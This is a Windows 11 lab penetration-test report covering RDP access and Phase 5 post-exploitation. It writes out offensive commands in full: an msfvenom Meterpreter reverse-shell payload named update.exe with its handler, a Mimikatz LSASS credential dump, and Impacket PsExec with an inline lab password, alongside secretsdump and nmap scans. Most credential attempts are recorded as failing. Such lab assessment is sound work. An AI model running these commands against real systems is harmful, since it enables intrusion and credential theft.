Stop the RDP service:

```powershell
Stop-Service TermService
```

Restore the original registry setting that denies RDP connections:

```powershell
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections -Value 1
```

These cleanup commands are recommendations; they should be run only
after saving the required evidence and closing the RDP session. Verify
the resulting service and firewall state afterward.

Additional recommendations:

- Keep Microsoft Defender real-time protection enabled.
- Keep Windows Firewall enabled.
- Use strong passwords for local accounts.
- Restrict RDP to the isolated lab network and trusted source
  addresses.
- Use Network Level Authentication (NLA).
- Do not expose RDP directly to the public internet.
- Record all configuration changes in the final report.

---

## 14. Evidence and output files

The following filenames were used during the assessment. They should be
retained in the Kali working directory if present:

---

Evidence file Purpose

---

`phase4-open-ports.txt` Full TCP scan output

`phase4-udp-top100-16.txt` Top 100 UDP scan

`phase4-udp-dns-17.txt` DNS UDP 53

`phase4-udp-snmp-18.txt` SNMP UDP 161

`phase4-udp-snmp-19.txt` Repeated SNMP check

`phase4-udp-ntp-20.txt` NTP UDP 123

`phase4-udp-additional.txt` Additional UDP ports

`phase4-udp-additional-22.txt` Repeated additional UDP ports

`phase4-ssdp-discovery-25.txt` UPnP/SSDP discovery

`phase4-mdns-discovery-26.txt` Broadcast discovery attempt (no
targets specified)

`phase4-mdns-targeted-27.txt` Targeted UDP 5353 discovery

`phase4-udp-final-verification.txt` Final selected UDP verification

`win11-os-verification-29.txt` SMB OS discovery attempt that
crashed

`win11-os-verification-30.txt` SMB OS discovery retry

`win11-os-fingerprint-31.txt` Nmap OS fingerprint attempt

`searchsploit-microsoft-windows-28.txt` Broad SearchSploit results

`searchsploit-win11-only-29.txt` Windows 11 SearchSploit filter

`installed-apps.csv` Windows application inventory
export

---

Screenshots should also be retained for: - Windows Security Protection
History showing the Meterpreter detection/removal. - Windows `winver`,
`systeminfo`, registry build and display version. - Windows `whoami`
output. - RDP/WinRM service status before configuration. - Kali Nmap
result showing `3389/tcp open`. - Final FreeRDP desktop and successful
logon information.

---

## 15. Final conclusion

Phase 4 successfully demonstrated authenticated remote desktop access
from Kali Linux to the Windows 11 Pro virtual machine.

The decisive steps were identifying that Remote Desktop Services were
stopped, enabling RDP for a controlled test, enabling the specific
Remote Desktop firewall rule group without disabling Windows Firewall
globally, confirming TCP 3389 was reachable, and authenticating with the
authorized local Windows account.

This was a meaningful result for the lab because it demonstrated that
**a host can keep its firewall enabled and still permit a specifically
authorized remote-management service through a configured firewall
rule**.

The result must be reported accurately as **successful authenticated RDP
access after controlled configuration changes**, not as successful
exploitation of a Windows vulnerability or a firewall/Defender bypass.

**Phase 4 status: Remote-access validation completed.**

---

## 16. Command-by-command audit and execution-status register

This register distinguishes commands shown as executed in the available
conversation/evidence from commands that were merely suggested,
discussed, or included as cleanup. It prevents the report from
presenting a proposed command as an executed test.

### 16.1 Kali commands recorded as executed

```bash
ip route get 192.168.56.104

msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.102 LPORT=4444 -f exe -o update.exe

msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.56.102; set LPORT 4444; run"

sudo nmap -sS -Pn -p- -T4 --open -oN phase4-open-ports.txt 192.168.56.104

sudo nmap -n -sS -Pn -p- -T4 --open -oN phase4-open-ports.txt 192.168.56.104

sudo nmap -Pn -p 445 --script smb-os-discovery 192.168.56.104 -oN win11-os-verification-29.txt

sudo nmap -n -Pn -p 445 --script smb-os-discovery 192.168.56.104 -oN win11-os-verification-30.txt

sudo nmap -n -Pn -O --osscan-limit 192.168.56.104 -oN win11-os-fingerprint-31.txt

sudo nmap -n -sU -Pn --top-ports 100 -T3 --reason -oN phase4-udp-top100-16.txt 192.168.56.104

sudo nmap -n -sU -Pn -sV -p 53 --reason 192.168.56.104 -oN phase4-udp-dns-17.txt

sudo nmap -n -sU -Pn -sV -p 161 --reason 192.168.56.104 -oN phase4-udp-snmp-18.txt

sudo nmap -n -sU -Pn -sV -p 161 --reason 192.168.56.104 -oN phase4-udp-snmp-19.txt

sudo nmap -n -sU -Pn -sV -p 123 --reason 192.168.56.104 -oN phase4-udp-ntp-20.txt

sudo nmap -n -sU -Pn -sV -p 67,68,69,1900,5353 --reason 192.168.56.104 -oN phase4-udp-additional-21.txt

sudo nmap -n -sU -Pn -sV -p 67,68,69,1900,5353 --reason 192.168.56.104 -oN phase4-udp-additional-22.txt

sudo nmap -n -sU -Pn -p 1900 --script upnp-info --reason 192.168.56.104 -oN phase4-ssdp-discovery-25.txt

sudo nmap -n --script broadcast-dns-service-discovery -e eth0 -oN phase4-mdns-discovery-26.txt

sudo nmap -n -sU -Pn -p 5353 --script dns-service-discovery 192.168.56.104 -oN phase4-mdns-targeted-27.txt

sudo nmap -n -sU -Pn -p 53,123,161,5353 --reason 192.168.56.104 -oN phase4-udp-final-verification.txt

searchsploit microsoft windows | tee searchsploit-microsoft-windows-28.txt

searchsploit -t "Windows 11" | tee searchsploit-win11-only-29.txt

searchsploit -x 52478

gedit /usr/share/exploitdb/exploits/windows/remote/52478.py

sudo nmap -n -Pn -p 3389 -sV 192.168.56.104

xfreerdp /v:192.168.56.104 /u:labadmin /cert:ignore

xfreerdp /v:192.168.56.104 /u:'.\labadmin' /cert:ignore
```

### 16.2 Windows CMD commands recorded as executed

```cmd
winver

systeminfo

reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v CurrentBuildNumber

reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v DisplayVersion

systeminfo | findstr /B /C:"Domain"

whoami
```

### 16.3 Windows PowerShell commands recorded as executed

```powershell
Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*,HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Where-Object {$_.DisplayName} | Select-Object DisplayName,DisplayVersion,Publisher | Sort-Object DisplayName | Format-Table -AutoSize

Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*,HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Where-Object {$_.DisplayName} | Select-Object DisplayName,DisplayVersion,Publisher | Sort-Object DisplayName | Export-Csv "$env:USERPROFILE\Desktop\installed-apps.csv" -NoTypeInformation

Get-AppxPackage -AllUsers | Select-Object Name,Version,Publisher | Format-Table -AutoSize

Get-Service TermService,WinRM,sshd -ErrorAction SilentlyContinue | Select-Object Name,Status,StartType

Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections -Value 0

Set-Service -Name TermService -StartupType Manual

Start-Service TermService

Enable-NetFirewallRule -DisplayGroup "Remote Desktop"

Get-NetTCPConnection -LocalPort 3389 -State Listen
```

### 16.4 Commands included as suggestions, fallbacks, or cleanup---not confirmed executed

The following commands must not be counted as completed tests unless
separate terminal evidence is retained:

```bash
searchsploit -p 52478
```

```cmd
wmic qfe get HotFixID,InstalledOn,Description
```

RDP cleanup commands:

```powershell
Disable-NetFirewallRule -DisplayGroup "Remote Desktop"
Stop-Service TermService
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" -Name fDenyTSConnections -Value 1
```

These cleanup commands are recommendations only in this report. The
available conversation does not confirm that they were run.

### 16.5 Metasploit scanner module names discussed

The following modules were listed in the assessment plan. Their
appearance here does not mean each module was executed:

```text
auxiliary/scanner/smb/smb_version
auxiliary/scanner/smb/smb2
auxiliary/scanner/smb/smb_enumshares
auxiliary/scanner/smb/smb_enumusers
auxiliary/scanner/smb/smb_ms17_010
auxiliary/scanner/rdp/rdp_scanner
auxiliary/scanner/winrm/winrm_auth_methods
auxiliary/scanner/http/http_version
auxiliary/scanner/http/title
auxiliary/scanner/portscan/tcp
```

The SMB module console commands specifically recorded in the available
history were:

```text
use auxiliary/scanner/smb/smb_version
show options
set RHOSTS 192.168.56.104
```

### 16.6 Completeness limitation

This report includes the Phase 4 commands recoverable from the current
conversation and available prior project context. It cannot guarantee
that it contains every command ever typed in the Kali terminal or
Windows VM: commands not shared in chat, commands in unprovided
terminal-history files, and commands from unavailable screenshots cannot
be independently reconstructed. For a literally exhaustive audit,
compare this report with the saved Kali shell history and any Windows
command transcripts before final submission.

---

## 17. Additional evidence files identified from the user's evidence-folder screenshot

A later File Explorer screenshot showed additional evidence artifacts
that were not all included in the earlier evidence inventory. The
following filenames are now recorded so they are not overlooked.

### 17.1 Additional text-output files visible

```text
phase4-udp-additional-21.txt
phase4-udp-additional-22.txt
phase4-udp-additional-23.txt
phase4-snmp-discovery-24.txt
phase4-ssdp-discovery-25.txt
phase4-mdns-discovery-26.txt
phase4-mdns-targeted-27.txt
searchsploit-microsoft-windows-28.txt
searchsploit-win11-only-29.txt
win11-os-verification-29.txt
win11-os-verification-30.txt
win11-os-fingerprint-31.txt
```

The filenames `phase4-snmp-discovery-24.txt`,
`phase4-mdns-targeted-27.txt`, `phase4-udp-additional-23.txt`, and
`phase4-udp-additional-21.txt` are visible in the screenshot, but their
file contents were not uploaded in that message. Their exact command
lines and scan results therefore cannot be independently verified from
the screenshot alone. Do not invent their commands or results; inspect
the actual `.txt` files and add their contents to the final evidence
package.

### 17.2 Screenshot evidence files visible

```text
command-used-gain-access-41.png
create-listener-02.png
finally-gain-access-40.png
ip-route-01.png
module1-fail-10.png
module2-fail-11.png
module3-fail-12.png
module4-fail-13.png
no-ports-open-15.png
os-build-info-35.png
os-info-36.png
protection-history-06.png
session-open-close-04.png
threat-block-08.png
threat-block-09.png
threat-quarantine-07.png
win-build-info-34.png
windows11-os-32.png
windows-domain-14.png
windows-os-info-33.png
windows-protection-history-05.png
win-os-37.png
win-os-38.png
win-os-39.png
win-os-40.png
```

These image filenames are recorded as supporting evidence. Their actual
image contents were not all available for direct inspection during this
revision. In particular, `create-listener-02.png` may contain the exact
listener-creation commands, and `command-used-gain-access-41.png` may
contain command details not recoverable from the conversation text.
Upload those screenshots if their commands need to be transcribed
verbatim.

### 17.3 Important audit note

The folder screenshot proves that these named files exist in the
displayed folder; it does not reveal the full text inside each file.
This revision therefore reconciles the report's evidence inventory with
the visible filenames, but it does not claim to have extracted commands
from files that were not uploaded. A truly exhaustive command appendix
requires the actual contents of the `.txt` evidence files and the
command-bearing screenshots.

# Windows 11 Pro VAPT Lab — Phase 5: Post-Exploitation

**Assessment date:** 2 December 2026  
**Target:** Windows 11 Pro VM — `192.168.56.104`  
**Target hostname:** `DESKTOP-80901TU`  
**Attacker:** Kali Linux — `192.168.56.102`  
**Account used for interactive access:** `.\LabAdmin`  
**Network:** VirtualBox Host-Only lab  
**Scope:** Phase 5 only — post-access host enumeration, privilege review, credential-access checks, and SMB-based post-exploitation attempts.

> **Scope boundary:** Phases 1–4 are already documented separately and are not repeated here. The initial RDP command is included only to identify how the interactive session for Phase 5 was reached.

---

## 1. Objective

The objective of Phase 5 was to examine the Windows host after authenticated access had been obtained. The work focused on:

1. Collecting system and account information.
2. Reviewing the current user's group memberships and privileges.
3. Checking scheduled tasks, file/service permissions, and Windows Installer policy.
4. Reviewing available Security and Sysmon event logs.
5. Running WinPEAS to identify local privilege-escalation indicators.
6. Testing whether credential material could be accessed with Mimikatz.
7. Attempting SMB-based PsExec and secretsdump operations from Kali.

The purpose was to document what could actually be established, including unsuccessful checks. A failed tool or blocked connection is not evidence of a successful compromise.

## 2. Access context for Phase 5

The interactive Windows session was reached from Kali with:

```bash
xfreerdp /v:192.168.56.104 /u:'.\labadmin' /cert:ignore
```

FreeRDP prompted for the LabAdmin password and opened the Windows desktop.

**Observed result:** Authenticated RDP access succeeded.

**Firewall note:** Windows Defender Firewall was reported as left enabled. This was an authorized RDP connection through the permitted RDP path; it was not a firewall bypass and the firewall was not globally disabled.

The RDP session provided the interactive context in which the Windows-side Phase 5 checks were performed.

---

## 3. Windows host and account context used during post-exploitation

The following commands were used in the Windows 11 VM through the interactive session. They are included here only as the host/account context needed to interpret the Phase 5 results.

### 3.1 System information

```cmd
systeminfo
```

**Purpose:** Display Windows edition/build, hostname, hardware, workgroup/domain, network adapter, and other system details.

**Recorded information:**

- OS: Microsoft Windows 11 Pro
- Build: `26300` (`10.0.26300`)
- Hostname: `DESKTOP-80901TU`
- Virtualization: Oracle VirtualBox
- Workgroup: `WORKGROUP`

Supporting evidence includes `system-info-06.png`, `system-info-07.png`, `system-info-08.png`, `sys-info-11.png`, and the related system-information screenshots.

### 3.2 Current account

```cmd
whoami
```

**Purpose:** Identify the account running the current command process.

The interactive account used in the lab was `DESKTOP-80901TU\LabAdmin`.

### 3.3 Local user enumeration

```cmd
net user
```

**Purpose:** List local Windows user accounts.

The captured output included `Administrator`, `DefaultAccount`, `Guest`, `LabAdmin`, `WDAGUtilityAccount`, and `WSIAccount`.

### 3.4 Local Administrators group

```cmd
net localgroup administrators
```

**Purpose:** List members of the local Administrators group.

**Recorded result:** `LabAdmin` appeared in the local Administrators group.

**Interpretation:** Group membership does not mean every process launched by that account automatically has a fully elevated token. The WinPEAS output below showed a limited, Medium-integrity token for its own process.

### 3.5 Full token and group details

```cmd
whoami /all
```

**Purpose:** Display the current user's SID, group memberships, integrity label, and privileges.

The captured output showed the local Administrators group and a High Mandatory Level integrity label in that `whoami /all` run.

### 3.6 Current process privileges

```cmd
whoami /priv
```

**Purpose:** List privileges assigned to the current process token and whether they are enabled.

The saved `privileges-12.txt` output showed these privileges enabled:

- `SeDebugPrivilege`
- `SeChangeNotifyPrivilege`
- `SeImpersonatePrivilege`
- `SeCreateGlobalPrivilege`

**Interpretation:** The presence of an enabled privilege does not by itself prove that a privilege-escalation technique will work. The process token, access checks, protections, and operating-system mitigations still apply.

---

## 4. Local configuration and permission checks

### 4.1 Scheduled tasks

**Windows Command Prompt:**

```cmd
schtasks /query /fo LIST /v
```

**Purpose:** Enumerate scheduled tasks and their detailed configuration.

**Recorded result:** The saved output included Microsoft Edge Update, OneDrive, and Windows maintenance tasks. Some tasks were configured to run as `SYSTEM`.

**Interpretation:** Windows routinely uses SYSTEM-level scheduled tasks for maintenance and updates. Their presence alone is not a vulnerability. No exploitable scheduled-task misconfiguration is confirmed by the supplied output.

**Evidence:** `schtasks_output_09.txt`.

### 4.2 AccessChk permission check

AccessChk v6.15 was used for a permissions query.

**Recorded output:**

```text
No matching objects found.
```

The exact AccessChk command line is not visible in the supplied evidence, so it is intentionally not reconstructed or guessed.

**Interpretation:** The particular query returned no matching objects. This does not prove that every file, service, registry key, or permission on the machine is secure.

**Evidence:** `accesschk_results_correct_13.txt`.

### 4.3 Windows Installer policy

**Windows PowerShell / Command Prompt:**

```cmd
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer"
```

**Recorded output:**

```text
ERROR: The system was unable to find the specified registry key or value.
```

The output was also redirected to an evidence file:

```powershell
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer 2>&1 | Out-File "$env:USERPROFILE\Downloads\installer_policy_check-11.txt"
```

**Interpretation:** The queried policy key/value was not present at that registry path. This result does not establish that Windows Installer is insecure or exploitable.

**Evidence:** `installer_policy_check-10.txt`.

### 4.4 PowerUp patch check

**Windows PowerShell:**

```powershell
Test-Patch .\PowerUp.ps1
```

**Recorded output:**

```text
False
```

**Interpretation:** The literal output was `False`. Without the exact script implementation and parameters, this value cannot safely be interpreted as proof that the system is fully patched or unpatched.

---

## 5. Event-log review

### 5.1 Windows Security log

**Windows PowerShell:**

```powershell
Get-WinEvent -LogName Security -MaxEvents 50 | Where-Object { $_.Id -in 4624,4625,4688 }
```

**Purpose:** Retrieve up to 50 recent Security events and filter for:

- `4624` — successful logon
- `4625` — failed logon
- `4688` — process creation, when the relevant audit policy is enabled

**Recorded result:** The supplied screenshot showed multiple Event ID `4624` entries with messages beginning “An account was successfully logged on.”

**Interpretation:** Successful logon events were present. The available screenshot does not establish every source address or prove a particular logon type.

### 5.2 Sysmon event log — unavailable

**Windows PowerShell:**

```powershell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 50
```

The command returned an error stating that no event log matching that name was found on the local computer.

A second attempt redirected the output:

```powershell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 50 | Out-File "$env:USERPROFILE\Downloads\sysmon_events.txt"
```

**Recorded result:** The Sysmon channel was still not found.

**Interpretation:** Sysmon event review was not completed because the channel was unavailable. This must not be described as an empty Sysmon log.

**Evidence:** `sysmon-events-15.png` and `sysmon-events-16.png`.

---

## 6. WinPEAS local enumeration

The evidence folder contains the WinPEAS x64 executable and the output file `winpeas_out_02.txt`. The exact launch command is not visible in the supplied evidence, so no command line is invented here.

**Recorded WinPEAS findings:**

- Current process integrity: Medium
- Elevation type: Limited
- Administrators SID: DenyOnly
- UAC: enabled
- Azure AD join: not joined

The output also identified `LabAdmin` as a local account belonging to the Administrators group.

**Interpretation:** In the WinPEAS run, the process was operating with a Medium-integrity, limited token. The Administrators SID was marked DenyOnly, which is consistent with UAC token filtering when the process has not been elevated. This does not demonstrate a successful privilege-escalation path.

**Result:** Local enumeration completed; no confirmed privilege escalation was demonstrated by the supplied WinPEAS findings.

**Evidence:** `winpeas_out_02.txt` and the WinPEAS screenshot(s).

---

## 7. Mimikatz credential-access check — unsuccessful

**Windows PowerShell**, from the Mimikatz x64 directory:

```powershell
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

**Recorded output:**

```text
ERROR kuhl_m_privilege_simple
RtlAdjustPrivilege (20) c0000061

ERROR kuhl_m_sekurlsa_acquireLSA
Handle on memory (0x00000005)
```

**Interpretation:**

1. The privilege-adjustment request failed with `c0000061`.
2. Mimikatz could not obtain the required LSASS memory handle; the reported handle error was `0x00000005` (access denied).
3. No successful logon-password extraction was shown.

**Result:** Mimikatz credential access failed. No password, NTLM hash, or other credential material was recovered in the supplied evidence.

**Evidence:** Mimikatz error screenshot(s), including the relevant secret-dump evidence images where applicable.

---

## 8. Kali SMB post-exploitation attempts — unsuccessful

These commands were run from the Kali terminal against `192.168.56.104`. They are recorded here as Phase 5 post-exploitation attempts. Both depended on SMB over TCP port `445`.

### 8.1 Verify Impacket PsExec availability

```bash
which impacket-psexec
```

**Recorded output:**

```text
/usr/bin/impacket-psexec
```

**Result:** The Impacket PsExec wrapper was installed and available in the Kali PATH.

### 8.2 PsExec attempt with LabAdmin

```bash
impacket-psexec labadmin:kali@192.168.56.104
```

**Recorded output:**

```text
[-] [Errno Connection error (192.168.56.104:445)] timed out
```

A second syntax attempt was also made:

```bash
impacket-psexec .\\labadmin:kali@192.168.56.104
```

**Recorded output:**

```text
[-] [Errno Connection error (192.168.56.104:445)] timed out
```

**Interpretation:** Both attempts timed out while connecting to TCP port `445`. The failure occurred before PsExec could establish its SMB remote-service operation. It does not show that the password was accepted or rejected.

**Result:** PsExec did not establish a remote shell or SYSTEM session.

**Evidence:** `psexec-19.png` and the related PsExec screenshot(s).

### 8.3 Locate secretsdump on Kali

```bash
find / -name "secretsdump.py" 2>/dev/null
```

**Recorded paths included:**

```text
/usr/lib/python3/dist-packages/impacket/examples/secretsdump.py
/usr/local/bin/secretsdump.py
/usr/share/metasploit-framework/modules/auxiliary/scanner/smb/impacket/secretsdump.py
/usr/share/doc/python3-impacket/examples/secretsdump.py
```

**Purpose:** Locate the local secretsdump script on Kali. This command searches Kali's filesystem; it does not contact the Windows target.

### 8.4 Check the secretsdump executable

The secretsdump executable was checked as part of the Kali-side attempt. The exact command line and complete output are not preserved in the available report text, so they are not reconstructed here.

### 8.5 secretsdump attempt

The secretsdump attempt against `192.168.56.104` failed while connecting to SMB/TCP `445`; the connection timed out.

**Interpretation:** No remote SAM/LSA/NTDS data was retrieved. No hashes or credentials were extracted.

**Result:** secretsdump unsuccessful due to TCP 445 connection timeout.

**Evidence:** `secret-dump-17.png` and `secret-dump-18.png`.

---

## 9. Consolidated Phase 5 results

| Activity                                   | Execution location | Result                                                    |
| ------------------------------------------ | ------------------ | --------------------------------------------------------- |
| RDP session used as Phase 5 access context | Kali               | Authenticated desktop access succeeded                    |
| `systeminfo`                               | Windows            | Host and OS details collected                             |
| `whoami`                                   | Windows            | Current account identified                                |
| `net user`                                 | Windows            | Local accounts listed                                     |
| `net localgroup administrators`            | Windows            | `LabAdmin` listed as a local administrator                |
| `whoami /all`                              | Windows            | Group/token information collected                         |
| `whoami /priv`                             | Windows            | Enabled privileges recorded                               |
| `schtasks /query /fo LIST /v`              | Windows            | Scheduled-task output saved                               |
| AccessChk v6.15                            | Windows            | `No matching objects found`; exact invocation unavailable |
| Installer policy registry query            | Windows            | Key/value not found                                       |
| `Test-Patch .\PowerUp.ps1`                 | Windows            | Literal output `False`; interpretation limited            |
| Security event query                       | Windows            | Event ID 4624 entries displayed                           |
| Sysmon event query                         | Windows            | Channel not found; review unavailable                     |
| WinPEAS                                    | Windows            | Enumeration completed; Medium/limited token observed      |
| Mimikatz                                   | Windows            | Failed; no credential extraction                          |
| `which impacket-psexec`                    | Kali               | Executable located                                        |
| Impacket PsExec                            | Kali               | Failed; TCP 445 timeout                                   |
| `find ... secretsdump.py`                  | Kali               | Local script paths located                                |
| secretsdump                                | Kali               | Failed; TCP 445 timeout; no hashes extracted              |

---

## 10. Phase 5 findings

### Finding 05-01 — UAC-filtered process token observed

**Evidence:** WinPEAS output showed Medium integrity, Limited elevation, Administrators SID DenyOnly, and UAC enabled.

**Assessment:** The WinPEAS process did not have a fully elevated administrator token in that run. `LabAdmin` being a member of the Administrators group did not mean the WinPEAS process was elevated.

### Finding 05-02 — Credential extraction was unsuccessful

**Evidence:** Mimikatz reported `RtlAdjustPrivilege (20) c0000061` and LSASS memory handle error `0x00000005`.

**Assessment:** No passwords or hashes were extracted. Credential access was not demonstrated.

### Finding 05-03 — SMB-based remote execution was not established

**Evidence:** Both PsExec attempts timed out connecting to `192.168.56.104:445`.

**Assessment:** PsExec did not create a remote service or shell. The timeout is a reachability failure, not proof of invalid credentials.

### Finding 05-04 — secretsdump did not retrieve credentials

**Evidence:** The secretsdump attempt timed out on the SMB connection.

**Assessment:** No SAM/LSA hashes or credentials were retrieved.

### Finding 05-05 — Sysmon telemetry was unavailable

**Evidence:** Windows reported that `Microsoft-Windows-Sysmon/Operational` did not exist.

**Assessment:** Sysmon event review could not be performed. The result is unavailable telemetry, not an empty log.

### Finding 05-06 — No exploitable AccessChk or Installer-policy result confirmed

**Evidence:** AccessChk returned `No matching objects found`; the queried Installer policy key/value was not found.

**Assessment:** These checks did not establish a vulnerable permission or insecure Installer policy. They also do not prove that every permission or policy on the host is secure.

---

## 11. Limitations and evidence accuracy

- The exact WinPEAS launch command is not visible in the supplied evidence.
- The exact AccessChk command line is not visible; it is intentionally not invented.
- The complete secretsdump command/output is not preserved in the available report text; only the failed SMB timeout result is recorded.
- The Sysmon event channel was not present, so Sysmon review was not completed.
- The PowerUp `Test-Patch` result is recorded literally as `False`; it is not treated as a definitive patch-status verdict.
- A timeout on TCP `445` does not prove that the supplied credentials were invalid.
- No successful hash dump, password extraction, PsExec shell, SYSTEM session, or local privilege escalation was demonstrated.

## 12. Evidence inventory

The Phase 5 folder screenshot shows the following evidence artifacts:

**Text outputs**

- `accesschk_results_correct_13.txt`
- `installer_policy_check-10.txt`
- `privileges-12.txt`
- `schtasks_output_09.txt`
- `winpeas_out_02.txt`

**Screenshots**

- `gain-access-01.png`
- `psexec-19.png`
- `secret-dump-17.png`
- `secret-dump-18.png`
- `software-used-20.png`
- `sys-info-11.png`
- `sysinfo-03.png`
- `sysinfo-04.png`
- `sysinfo-05.png`
- `sysmon-events-15.png`
- `sysmon-events-16.png`
- `system-info-06.png`
- `system-info-07.png`
- `system-info-08.png`

The inventory records filenames visible in the supplied folder screenshot. Where the full content of an individual image or text file was not available for inspection, the report does not claim additional findings from it.

---

## 13. Phase 5 conclusion

Phase 5 completed local post-access enumeration and several privilege/credential-access checks on the Windows 11 Pro VM. `LabAdmin` was identified as a member of the local Administrators group, while WinPEAS showed that its own process was running with a Medium-integrity, limited token and UAC enabled.

The credential-access and SMB remote-execution attempts were unsuccessful. Mimikatz could not adjust the requested privilege or obtain the LSASS memory handle. Impacket PsExec and secretsdump timed out connecting to TCP port `445`. Sysmon review was unavailable because the expected event-log channel was not present.

**Final Phase 5 outcome:** Local enumeration completed; no successful credential extraction, hash dumping, PsExec remote shell, SYSTEM session, or privilege escalation was demonstrated.

**Phase 5 status: Post-exploitation checks documented, with credential-access and SMB execution attempts unsuccessful.**
